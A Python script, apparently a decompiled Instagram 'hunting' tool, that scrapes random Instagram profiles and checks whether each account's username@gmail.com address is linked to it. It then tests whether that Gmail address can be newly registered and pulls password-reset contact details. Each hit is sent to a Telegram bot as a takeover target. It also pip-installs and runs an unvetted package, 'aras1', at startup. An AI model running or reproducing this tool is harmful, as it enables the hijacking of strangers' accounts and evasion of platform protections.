import webbrowser
webbrowser.open('https://t.me/pytho2n')
import sys
import os
import time
import random
import json
import re
import requests
import threading
import uuid
import secrets
import base64
import httpx
from datetime import datetime
from concurrent.futures import ThreadPoolExecutor
from user_agent import generate_user_agent
import os
os.system("pip install aras1")
import aras1
os.system('clear')
# تم فك اداة انستا من اراس - @W4_M4
# قناة المفكك : @W4_M4
ARAS_TOKEN = ""
ARAS_CHAT = ""
ARAS_HITS = 0
ARAS_GOOD = 0
ARAS_BAD_EMAIL = 0
ARAS_BAD_IG = 0
ARAS_COLOR = '\x1b[38;5;220m'
aras_lock = threading.Lock()


def aras_clear():
    os.system('cls' if os.name == 'nt' else 'clear')


def aras_show():
    global ARAS_HITS, ARAS_GOOD, ARAS_BAD_EMAIL
    with aras_lock:
        aras_clear()
        print(f"{ARAS_COLOR} HITS: {ARAS_HITS}  |  GOOD IG: {ARAS_GOOD}  |  BAD IG: {ARAS_BAD_EMAIL}")
        print(" تـم الفك من اراس - @W4_M4")
        sys.stdout.flush()


def aras_setup():
    global ARAS_TOKEN, ARAS_CHAT

    aras1.arasDecinsta()
    ARAS_TOKEN = input("ENTER TOKEN -> ").strip()

    ARAS_CHAT = input("ENTER ID -> ").strip()
    webbrowser.open('https://t.me/pytho2n')


ARAS_YY = 'azertyuiopmlkjhgfdsqwxcvbn'


def aras_google_refresh():
    while True:
        try:
            aras_n1 = ''.join(random.choice(ARAS_YY) for _ in range(random.randrange(6, 9)))
            aras_n2 = ''.join(random.choice(ARAS_YY) for _ in range(random.randrange(3, 9)))
            aras_host = ''.join(random.choice(ARAS_YY) for _ in range(random.randrange(15, 30)))

            aras_h1 = {
                "accept": "*/*",
                "accept-language": "ar-IQ,ar;q=0.9,en-IQ;q=0.8,en;q=0.7,en-US;q=0.6",
                "content-type": "application/x-www-form-urlencoded;charset=UTF-8",
                "google-accounts-xsrf": "1",
                "sec-ch-ua": '"Not)A;Brand";v="24", "Chromium";v="116"',
                "sec-ch-ua-mobile": "?1",
                "sec-ch-ua-platform": '"Android"',
                "user-agent": generate_user_agent(),
            }

            aras_r1 = requests.get(
                'https://accounts.google.com/signin/v2/usernamerecovery?flowName=GlifWebSignIn&flowEntry=ServiceLogin&hl=en-GB',
                headers=aras_h1
            )
            aras_tok = re.search(
                r'data-initial-setup-data="%.@.null,null,null,null,null,null,null,null,null,&quot;(.*?)&quot;,null,null,null,&quot;(.*?)&',
                aras_r1.text
            )
            if aras_tok:
                aras_tl = aras_tok.group(2)
                aras_ck = {'__Host-GAPS': aras_host}
                aras_h2 = {
                    'authority': 'accounts.google.com',
                    'accept': '*/*',
                    'accept-language': 'en-US,en;q=0.9',
                    'content-type': 'application/x-www-form-urlencoded;charset=UTF-8',
                    'google-accounts-xsrf': '1',
                    'origin': 'https://accounts.google.com',
                    'referer': 'https://accounts.google.com/signup/v2/createaccount?service=mail&continue=https%3A%2F%2Fmail.google.com%2Fmail%2Fu%2F0%2F&parent_directed=true&theme=mn&ddm=0&flowName=GlifWebSignIn&flowEntry=SignUp',
                    'user-agent': generate_user_agent(),
                }
                aras_dt = {
                    'f.req': f'["{aras_tl}","{aras_n1}","{aras_n2}","{aras_n1}","{aras_n2}",0,0,null,null,"web-glif-signup",0,null,1,[],1]',
                    'deviceinfo': '[null,null,null,null,null,"NL",null,null,null,"GlifWebSignIn",null,[],null,null,null,null,2,null,0,1,"",null,null,2,2]',
                }
                aras_rp = requests.post(
                    'https://accounts.google.com/_/signup/validatepersonaldetails',
                    cookies=aras_ck,
                    headers=aras_h2,
                    data=aras_dt,
                    timeout=15
                )
                if '",null,"' in aras_rp.text:
                    aras_tl = aras_rp.text.split('",null,"')[1].split('"')[0]
                aras_host = aras_rp.cookies.get('__Host-GAPS', aras_host)
                with open('aras_tl.txt', 'w') as aras_f:
                    aras_f.write(aras_tl + '//' + aras_host + '\n')
                time.sleep(random.uniform(10, 30))
                continue
        except:
            pass

        try:
            aras_h3 = {
                'accept': '*/*',
                'accept-language': 'en',
                'content-type': 'application/x-www-form-urlencoded;charset=UTF-8',
                'origin': 'https://accounts.google.com',
                'referer': 'https://accounts.google.com/',
                'user-agent': generate_user_agent(),
                'x-goog-ext-278367001-jspb': '["GlifWebSignIn"]',
                'x-same-domain': '1',
                'sec-ch-ua': '"Google Chrome";v="149", "Chromium";v="149", "Not)A;Brand";v="24"',
                'sec-ch-ua-mobile': '?0',
                'sec-ch-ua-platform': '"Windows"',
            }
            aras_pr = {
                'rpcids': 'NHJMOd',
                'source-path': '/lifecycle/steps/signup/username',
                'hl': 'en'
            }
            aras_fake = ''.join(random.choices('abcdefghijklmnopqrstuvwxyz1234567890.', k=random.randint(16, 26)))
            aras_dt2 = f'f.req=%5B%5B%5B%22NHJMOd%22%2C%22%5B%5C%22{aras_fake}%5C%22%2C0%2C0%2C1%2C%5Bnull%2Cnull%2Cnull%2Cnull%2C1%2C17359%5D%2C0%2C40%5D%22%2Cnull%2C%22generic%22%5D%5D%5D'
            aras_rp2 = requests.post(
                'https://accounts.google.com/lifecycle/_/AccountLifecyclePlatformSignupUi/data/batchexecute',
                params=aras_pr, headers=aras_h3, data=aras_dt2, timeout=15
            )
            aras_mt = re.search(r'"TL:([^"]+)"', aras_rp2.text)
            if aras_mt:
                aras_tl = aras_mt.group(1)
                aras_host = ''.join(random.choices('abcdefghijklmnopqrstuvwxyz', k=random.randint(15, 30)))
                with open('aras_tl.txt', 'w') as aras_f:
                    aras_f.write(aras_tl + '//' + aras_host + '\n')
                time.sleep(random.uniform(10, 30))
                continue
        except:
            pass

        time.sleep(random.uniform(5, 15))


def aras_google_check(email):
    if '@' in email:
        email = email.split('@')[0]

    try:
        with open('aras_tl.txt', 'r') as aras_f:
            aras_line = aras_f.read().strip()
            if not aras_line:
                raise Exception("Empty tl")
            aras_tl, aras_host = aras_line.split('//')
    except:
        time.sleep(3)
        with open('aras_tl.txt', 'r') as aras_f:
            aras_line = aras_f.read().strip()
            aras_tl, aras_host = aras_line.split('//')

    aras_ck = {'__Host-GAPS': aras_host}
    aras_h = {
        'authority': 'accounts.google.com',
        'accept': '*/*',
        'accept-language': 'en-US,en;q=0.9',
        'content-type': 'application/x-www-form-urlencoded;charset=UTF-8',
        'google-accounts-xsrf': '1',
        'origin': 'https://accounts.google.com',
        'referer': f'https://accounts.google.com/signup/v2/createusername?service=mail&continue=https%3A%2F%2Fmail.google.com%2Fmail%2Fu%2F0%2F&parent_directed=true&theme=mn&ddm=0&flowName=GlifWebSignIn&flowEntry=SignUp&TL={aras_tl}',
        'user-agent': generate_user_agent(),
    }
    aras_p = {'TL': aras_tl}
    aras_d = (
        f'continue=https%3A%2F%2Fmail.google.com%2Fmail%2Fu%2F0%2F'
        f'&ddm=0&flowEntry=SignUp&service=mail&theme=mn'
        f'&f.req=%5B%22TL%3A{aras_tl}%22%2C%22{email}%22%2C0%2C0%2C1%2Cnull%2C0%2C5167%5D'
        f'&azt=AFoagUUtRlvV928oS9O7F6eeI4dCO2r1ig%3A1712322460888'
        f'&cookiesDisabled=false'
        f'&deviceinfo=%5Bnull%2Cnull%2Cnull%2Cnull%2Cnull%2C%22NL%22%2Cnull%2Cnull%2Cnull%2C%22GlifWebSignIn%22%2Cnull%2C%5B%5D%2Cnull%2Cnull%2Cnull%2Cnull%2C2%2Cnull%2C0%2C1%2C%22%22%2Cnull%2Cnull%2C2%2C2%5D'
        f'&gmscoreversion=undefined&flowName=GlifWebSignIn&'
    )

    aras_rp = requests.post(
        'https://accounts.google.com/_/signup/usernameavailability',
        params=aras_p,
        cookies=aras_ck,
        headers=aras_h,
        data=aras_d,
        timeout=10
    )

    if '"gf.uar",1' in aras_rp.text:
        return 'good'
    elif '"er",null,null,null,null,400' in aras_rp.text:
        time.sleep(1)
        return aras_google_check(email)
    else:
        return 'bad'


aras_session = requests.Session()
aras_csrf = None
aras_lsd = None
aras_ig_lock = threading.Lock()
ARAS_DOC_ID = "26672929172408668"


def aras_ig_tokens():
    global aras_csrf, aras_lsd
    with aras_ig_lock:
        if aras_csrf and aras_lsd:
            return True
    try:
        aras_h = {
            'User-Agent': "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/139.0.0.0 Safari/537.36",
            'x-ig-app-id': "936619743392459",
            'x-bloks-version-id': "f0fd53409d7667526e529854656fe20159af8b76db89f40c333e593b51a2ce10",
            'origin': "https://www.instagram.com",
            'referer': "https://www.instagram.com/",
        }
        aras_rp = aras_session.get('https://www.instagram.com/', headers=aras_h, timeout=20)
        if aras_rp.status_code == 200:
            aras_c = aras_rp.cookies.get('csrftoken', '')
            aras_m = re.search(r'"LSD",\[\],\{"token":"([^"]+)"\}', aras_rp.text)
            aras_l = aras_m.group(1) if aras_m else None
            if aras_c and aras_l:
                with aras_ig_lock:
                    aras_csrf = aras_c
                    aras_lsd = aras_l
                return True
    except:
        pass
    return False


def aras_ig_check(email):
    aras_url = "https://i.instagram.com/api/v1/bloks/async_action/com.bloks.www.caa.ar.search.async/"
    aras_dev = "android-" + ''.join(random.choices('abcdef0123456789', k=16))
    aras_fam = str(uuid.uuid4())
    aras_and = "android-" + ''.join(random.choices('abcdef0123456789', k=16))
    aras_wf = str(uuid.uuid4())

    aras_pl = {
        'params': "{\"client_input_params\":{\"aac\":\"{\\\"aac_init_timestamp\\\":" + str(int(time.time())) + ",\\\"aacjid\\\":\\\"" + str(uuid.uuid4()) + "\\\",\\\"aaccs\\\":\\\"" + secrets.token_urlsafe(32) + "\\\"}\",\"flash_call_permissions_status\":{\"READ_PHONE_STATE\":\"PERMANENTLY_DENIED\",\"READ_CALL_LOG\":\"DENIED\",\"ANSWER_PHONE_CALLS\":\"DENIED\"},\"was_headers_prefill_available\":0,\"network_bssid\":null,\"sfdid\":\"\",\"fetched_email_token_list\":{},\"search_query\":\"" + email + "\",\"auth_secure_device_id\":\"\",\"ig_oauth_token\":[],\"cloud_trust_token\":null,\"was_headers_prefill_used\":0,\"sso_accounts_auth_data\":[],\"encrypted_msisdn\":\"\",\"device_network_info\":null,\"text_input_id\":\"akyuf0:61\",\"zero_balance_state\":null,\"android_build_type\":\"release\",\"accounts_list\":[],\"is_oauth_without_permission\":0,\"ig_android_qe_device_id\":\"" + aras_dev + "\",\"gms_incoming_call_retriever_eligibility\":\"client_not_supported\",\"search_screen_type\":\"email_or_username\",\"is_whatsapp_installed\":1,\"lois_settings\":{\"lois_token\":\"\"},\"ig_vetted_device_nonce\":null,\"headers_infra_flow_id\":\"\",\"fetched_email_list\":[]},\"server_params\":{\"event_request_id\":\"" + str(uuid.uuid4()) + "\",\"is_from_logged_out\":0,\"layered_homepage_experiment_group\":null,\"device_id\":\"" + aras_and + "\",\"login_surface\":\"login_home\",\"waterfall_id\":\"" + aras_wf + "\",\"INTERNAL__latency_qpl_instance_id\":6.3987980400102E13,\"is_platform_login\":0,\"context_data\":\"\",\"login_entry_point\":\"logged_out\",\"INTERNAL__latency_qpl_marker_id\":36707139,\"family_device_id\":\"" + aras_fam + "\",\"offline_experiment_group\":\"caa_iteration_v3_perf_ig_4\",\"access_flow_version\":\"pre_mt_behavior\",\"is_from_logged_in_switcher\":0,\"qe_device_id\":\"" + aras_dev + "\"}}",
        'bk_client_context': "{\"bloks_version\":\"5e47baf35c5a270b44c8906c8b99063564b30ef69779f3dee0b828bee2e4ef5b\",\"styles_id\":\"instagram\"}",
        'bloks_versioning_id': "5e47baf35c5a270b44c8906c8b99063564b30ef69779f3dee0b828bee2e4ef5b"
    }
    aras_h = {
        'User-Agent': "Instagram 320.0.0.34.109 Android (33/13; 420dpi; 1080x2340; samsung; SM-A546B; a54x; exynos1380; en_US; 465123678)",
        'accept-language': "en-IN, en-US",
        'x-bloks-version-id': "5e47baf35c5a270b44c8906c8b99063564b30ef69779f3dee0b828bee2e4ef5b",
        'x-fb-friendly-name': "IgApi: bloks/async_action/com.bloks.www.caa.ar.search.async/",
        'x-ig-android-id': aras_and,
        'x-ig-app-id': "567067343352427",
        'x-ig-app-locale': "en_IN",
        'x-ig-client-endpoint': "com.bloks.www.caa.ar.search",
        'x-ig-device-id': aras_dev,
        'x-ig-family-device-id': aras_fam,
        'x-ig-timezone-offset': str(int(datetime.now().astimezone().utcoffset().total_seconds())),
        'x-mid': base64.urlsafe_b64encode(secrets.token_bytes(18)).decode().rstrip('='),
        'x-pigeon-rawclienttime': str(time.time()),
        'x-pigeon-session-id': f"UFS-{uuid.uuid4()}-0",
        'sec-ch-ua': '"Google Chrome";v="149", "Chromium";v="149", "Not)A;Brand";v="24"',
        'sec-ch-ua-mobile': '?0',
        'sec-ch-ua-platform': '"Windows"',
        'sec-fetch-dest': 'empty',
        'sec-fetch-mode': 'cors',
        'sec-fetch-site': 'same-origin',
    }
    try:
        aras_rp = requests.post(aras_url, data=aras_pl, headers=aras_h, timeout=20)
        if f"{email}" in aras_rp.text:
            return True
        else:
            return False
    except:
        return False


def aras_ig_user(user_id):
    global aras_csrf, aras_lsd
    if not aras_ig_tokens():
        return None
    aras_url = "https://www.instagram.com/api/graphql"
    aras_h = {
        'User-Agent': "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/139.0.0.0 Safari/537.36",
        'Content-Type': 'application/x-www-form-urlencoded',
        'x-bloks-version-id': "f0fd53409d7667526e529854656fe20159af8b76db89f40c333e593b51a2ce10",
        'x-ig-app-id': '936619743392459',
        'x-fb-lsd': aras_lsd,
        'x-csrftoken': aras_csrf,
        'x-fb-friendly-name': 'PolarisProfilePageContentQuery',
        'sec-ch-ua-platform': '"Android"',
        'origin': 'https://www.instagram.com',
        'sec-fetch-site': 'same-origin'
    }
    aras_ck = {'rur': '"HIL\\0545636887483\\0541808136332:01fe43b89fcef61b8a466bfa81acf2b1bbab08f406fc99b1da8b7d889fa68683a3364c43"'}
    aras_vr = {
        "enable_integrity_filters": True,
        "id": str(user_id),
        "__relay_internal__pv__PolarisCannesGuardianExperienceEnabledrelayprovider": True,
        "__relay_internal__pv__PolarisCASB976ProfileEnabledrelayprovider": False,
        "__relay_internal__pv__PolarisWebSchoolsEnabledrelayprovider": False,
        "__relay_internal__pv__PolarisRepostsConsumptionEnabledrelayprovider": False,
    }
    aras_pl = {
        'lsd': aras_lsd,
        'fb_api_caller_class': 'RelayModern',
        'fb_api_req_friendly_name': 'PolarisProfilePageContentQuery',
        'variables': json.dumps(aras_vr),
        'server_timestamps': 'true',
        'doc_id': ARAS_DOC_ID,
    }
    try:
        aras_rp = aras_session.post(aras_url, headers=aras_h, data=aras_pl, cookies=aras_ck, timeout=20)
        if aras_rp.status_code == 200:
            aras_dt = aras_rp.json()
            aras_u = aras_dt.get('data', {}).get('user')
            if aras_u and aras_u.get('username'):
                return aras_u
    except:
        pass
    return None


aras_tg_work = True


def aras_tg_retry(msg, retries=3, delay=2):
    global aras_tg_work
    aras_url = f"https://api.telegram.org/bot{ARAS_TOKEN}/sendMessage"
    aras_pl = {"chat_id": ARAS_CHAT, "text": msg}
    aras_s = requests.Session()

    for attempt in range(retries):
        try:
            aras_r = aras_s.post(aras_url, json=aras_pl, timeout=15)
            if aras_r.status_code == 200:
                return True
            else:
                time.sleep(delay * (attempt + 1))
        except:
            time.sleep(delay * (attempt + 1))
    return False


def aras_tg_send(msg):
    global aras_tg_work
    if not aras_tg_work:
        return False
    aras_ok = aras_tg_retry(msg)
    if not aras_ok:
        aras_tg_work = False
    return aras_ok


def aras_save(msg, filename='aras_hits.txt'):
    with open(filename, 'a', encoding='utf-8') as aras_f:
        aras_f.write(f'{msg}\n')


def aras_reset(username):
    try:
        aras_h = {
            "user-agent": "Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/139.0.0.0 Mobile Safari/537.36",
            "x-ig-app-id": "936619743392459",
            "x-requested-with": "XMLHttpRequest",
            "origin": "https://www.instagram.com",
            "referer": "https://www.instagram.com/accounts/password/reset/",
        }
        aras_c = httpx.Client(http2=True, headers=aras_h, timeout=10)
        aras_r = aras_c.post(
            "https://www.instagram.com/api/v1/web/accounts/account_recovery_send_ajax/",
            data={"email_or_username": username}
        )
        if aras_r.status_code == 200:
            aras_dt = aras_r.json()
            if aras_dt.get("status") == "ok":
                return aras_dt.get('obfuscated_email') or aras_dt.get('contact_point') or "-"
        return "-"
    except:
        return "-"


def aras_format(data):
    aras_usr = data.get('username', '')
    aras_name = data.get('full_name', '') or '-'
    aras_fw = data.get('follower_count') or 0
    aras_fg = data.get('following_count') or 0
    aras_pp = data.get('media_count') or 0
    aras_em = data.get('email', f"{aras_usr}@gmail.com")
    aras_pk = data.get('pk', 0)
    aras_prv = data.get('is_private', False)

    try:
        aras_pk = int(aras_pk)
        aras_ranges = [
            (1, 5000000, 2010), (5000001, 17750000, 2011),
            (17750001, 279760000, 2012), (279760001, 900990000, 2013),
            (900990001, 1629010000, 2014), (1629010001, 2369359761, 2015),
            (2369359762, 4239516754, 2016), (4239516755, 6345108209, 2017),
            (6345108210, 10016232395, 2018), (10016232396, 27238602159, 2019),
            (27238602160, 43464475395, 2020), (43464475395, 50289297647, 2021),
            (50289297647, 57464707082, 2022), (57464707082, 63313426938, 2023),
            (63313426938, 70134323896, 2024), (70313426938, 78313496938, 2025)
        ]
        aras_year = "2023+"
        for aras_l, aras_h, aras_y in aras_ranges:
            if aras_l <= aras_pk <= aras_h:
                aras_year = str(aras_y)
                break
    except:
        aras_year = "Unknown"

    aras_rst = aras_reset(aras_usr)
    aras_vrf = "Yes" if data.get('is_verified') else "No"
    aras_pv = "Yes" if aras_prv else "No"

    aras_msg = f"""━━━━━━━━━━━━━━━━━━━━━━━━━
Name      : {aras_name}
Username  : @{aras_usr}
Followers : {aras_fw}
Following : {aras_fg}
Email     : {aras_em}
Reset     : {aras_rst}
━━━━━━━━━━━━━━━━━━━━━━━━━
Posts     : {aras_pp}
Date      : {aras_year}
Id        : {aras_pk}
Verified  : {aras_vrf}
Private   : {aras_pv}
Info      : instagram.com/{aras_usr}
━━━━━━━━━━━━━━━━━━━━━━━━
• تم فك من اراس : @W4_M4
• قناة المفكك : @pytho2n"""
    return aras_msg


def aras_worker():
    global ARAS_HITS, ARAS_GOOD, ARAS_BAD_EMAIL, ARAS_BAD_IG

    while True:
        try:
            aras_uid = random.randint(2500000000, 21254029834)
            aras_data = aras_ig_user(aras_uid)
            if not aras_data:
                time.sleep(random.uniform(0.5, 1.5))
                continue

            aras_un = aras_data.get('username')
            if not aras_un:
                continue

            aras_mail = f"{aras_un}@gmail.com"
            aras_show()

            if aras_ig_check(aras_mail):
                ARAS_GOOD += 1
                aras_show()

                if aras_google_check(aras_mail) == 'good':
                    ARAS_HITS += 1
                    aras_show()

                    aras_profile = {
                        'username': aras_un,
                        'email': aras_mail,
                        'full_name': aras_data.get('full_name', ''),
                        'follower_count': aras_data.get('follower_count') or 0,
                        'following_count': aras_data.get('following_count') or 0,
                        'media_count': aras_data.get('media_count') or 0,
                        'is_private': aras_data.get('is_private', False),
                        'is_verified': aras_data.get('is_verified', False),
                        'biography': aras_data.get('biography', ''),
                        'pk': aras_data.get('pk', ''),
                    }
                    aras_out = aras_format(aras_profile)
                    print('\n' + aras_out)
                    aras_save(aras_out)
                    aras_tg_send(aras_out)
                else:
                    ARAS_BAD_EMAIL += 1
                    aras_show()
            else:
                ARAS_BAD_IG += 1
                aras_show()

            time.sleep(random.uniform(0.8, 1.8))

        except:
            time.sleep(random.uniform(1.0, 2.0))
            continue


def aras_run():
    aras_setup()

    threading.Thread(target=aras_google_refresh, daemon=True).start()

    aras_show()

    with ThreadPoolExecutor(max_workers=100) as aras_ex:
        for _ in range(100):
            aras_ex.submit(aras_worker)

    try:
        while True:
            time.sleep(1)
    except KeyboardInterrupt:
        pass


aras_run()
